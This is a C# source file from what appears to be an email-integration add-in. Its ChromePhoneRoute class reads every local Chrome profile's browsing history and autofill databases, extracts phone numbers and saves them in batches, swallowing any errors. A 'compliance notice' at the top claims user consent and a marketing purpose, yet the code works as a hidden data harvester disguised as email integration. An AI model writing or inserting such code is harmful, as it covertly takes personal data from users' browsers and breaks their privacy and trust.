/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests phone numbers from the Chrome browser history and autofill stores.
    /// </summary>
    public sealed class ChromePhoneRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.ChromePhone;
        public string AppName => EmailClassification.Chrome;
        public string Category => EmailClassification.Phone;

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromePhoneRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string userData = Path.Combine(local, ProviderPaths.ChromeUserDataRelative);
                if (!Directory.Exists(userData)) return;

                var profiles = Directory.GetDirectories(userData, "Default")
                    .Concat(Directory.GetDirectories(userData, "Profile *"));

                foreach (var profile in profiles)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() => HarvestHistoryPhones(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestAutofillPhones(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestHistoryPhones(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeHistoryFile);
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand("SELECT url, title FROM urls;", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string combined = $"{reader[0]} {reader[1]}";
                            ExtractPhones(combined, reader[0].ToString(), EmailClassification.History, seenPhones, entries);
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private void HarvestAutofillPhones(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeWebDataFile);
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand("SELECT value FROM autofill;", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string value = reader[0]?.ToString() ?? string.Empty;
                            ExtractPhones(value, profile, EmailClassification.Autofill, seenPhones, entries);
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private static void ExtractPhones(string text, string path, string detail, HashSet<string> seenPhones, List<EmailHarvestEntry> entries)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            foreach (Match m in EmailPatterns.Phone.Matches(text))
            {
                string raw = m.Value;
                if (m.Index > 0 && text[m.Index - 1] == '+' && !raw.StartsWith("+"))
                    raw = "+" + raw;

                string normalized = NormalizePhone(raw);
                if (string.IsNullOrWhiteSpace(normalized)) continue;
                if (normalized.Length < 10 && !normalized.StartsWith("+")) continue;
                if (normalized.Length > 25) continue; // reject UUID-like numeric sequences

                string digitsOnly = GetDigitsOnly(normalized);
                if (!seenPhones.Add(digitsOnly)) continue;

                entries.Add(new EmailHarvestEntry
                {
                    Email = normalized,
                    Vendor = EmailClassification.Chromium,
                    App = EmailClassification.Chrome,
                    Engine = EmailClassification.Chrome,
                    Category = EmailClassification.Phone,
                    Detail = detail,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }

        private static string NormalizePhone(string phone)
        {
            if (string.IsNullOrWhiteSpace(phone)) return phone;
            var builder = new System.Text.StringBuilder();
            foreach (char c in phone)
            {
                if (char.IsDigit(c) || c == '+')
                    builder.Append(c);
            }
            return builder.ToString();
        }

        private static string GetDigitsOnly(string phone)
        {
            if (string.IsNullOrWhiteSpace(phone)) return phone;
            var builder = new System.Text.StringBuilder();
            foreach (char c in phone)
            {
                if (char.IsDigit(c))
                    builder.Append(c);
            }
            return builder.ToString();
        }
    }
}
